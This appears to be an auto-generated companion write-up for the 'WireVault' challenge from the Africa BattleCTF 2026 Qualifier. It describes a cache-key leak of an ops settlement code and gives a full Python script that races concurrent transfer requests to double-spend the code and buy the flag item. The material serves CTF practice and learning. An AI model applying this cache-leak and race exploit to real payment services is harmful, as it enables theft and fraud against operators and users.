# WireVault — ops settlement code leaked from cache, then raced

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8C091B126BC2CA1A`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: WIREVAULT.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/WIREVAULT.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

WireVault — 71 points. WireVault is an internal payment/settlement service. There's a wallet that apparently nobody but ops can fund. The application is an Express wallet with registration, login, a balance, an item shop, and a transfer endpoint. The goal item is platinum_pass at 50,000 cents. Only an internal "ops" role can produce the settlement code that funds a wallet.

## Concept

WireVault — 71 points. WireVault is an internal payment/settlement service. There's a wallet that apparently nobody but ops can fund. The application is an Express wallet with registration, login, a balance, an item shop, and a transfer endpoint. The goal item is platinum_pass at 50,000 cents. Only an internal "ops" role can produce the settlement code that funds a wallet.

## Objective

Reproduce the documented solution for WireVault — ops settlement code leaked from cache, then raced and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Leak 1 — cached ops status
- Exploit

## Tools

python

## Phases

### analysis: Leak 1 — cached ops status

GET /api/admin/status returns 401 {"error":"unauthorized"} for a normal session, but openresty caches the successful ops response and does not include the session in the cache key. Polling the endpoint eventually returns a cached 200 with X-Cache: HIT: The code is valid for 300 seconds. A background poller that watches for a fresh transferAuthCode and fires immediately is enough.

**Expected:** {"status":"ok","role":"ops","transferAuthCode":"6d30388cfbe78ca85e4b671dd9a34542","expiresInSeconds":300}

### exploitation: Exploit

The purchase response contains the flag:

```python
import concurrent.futures as cf
import re
import requests
import time

BASE = "http://{target_ip}:3003"
USER, PASS = "u183208552", "pass1234"

s = requests.Session()
s.post(BASE + "/api/auth/register", json={"username": USER, "password": PASS})
s.post(BASE + "/api/auth/login", json={"username": USER, "password": PASS})

# Wait for a fresh cached ops response and grab the settlement code.
code = None
while code is None:
    r = s.get(BASE + "/api/admin/status", headers={"Cache-Control": "no-cache"})
    if r.status_code == 200 and "transferAuthCode" in r.text:
        code = re.search(r'"transferAuthCode":"([a-f0-9]+)"', r.text).group(1)
    else:
        time.sleep(1)

# Race the one-time settlement check before the 300s TTL expires.
cookies = s.cookies.get_dict()

def settle(_):
    ss = requests.Session()
    ss.cookies.update(cookies)
    return ss.post(BASE + "/api/wallet/transfer", json={"authCode": code}).status_code

with cf.ThreadPoolExecutor(max_workers=20) as ex:
    list(ex.map(settle, range(20)))

print(s.get(BASE + "/api/wallet/balance").text)          # balance: 100000
print(s.post(BASE + "/api/wallet/buy", json={"item": "platinum_pass"}).text)
```

**Expected:** {"status":"purchased","item":"platinum_pass","balance":50000,"flag":"<REDACTED_FLAG>"}

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `WIREVAULT.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/WIREVAULT.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
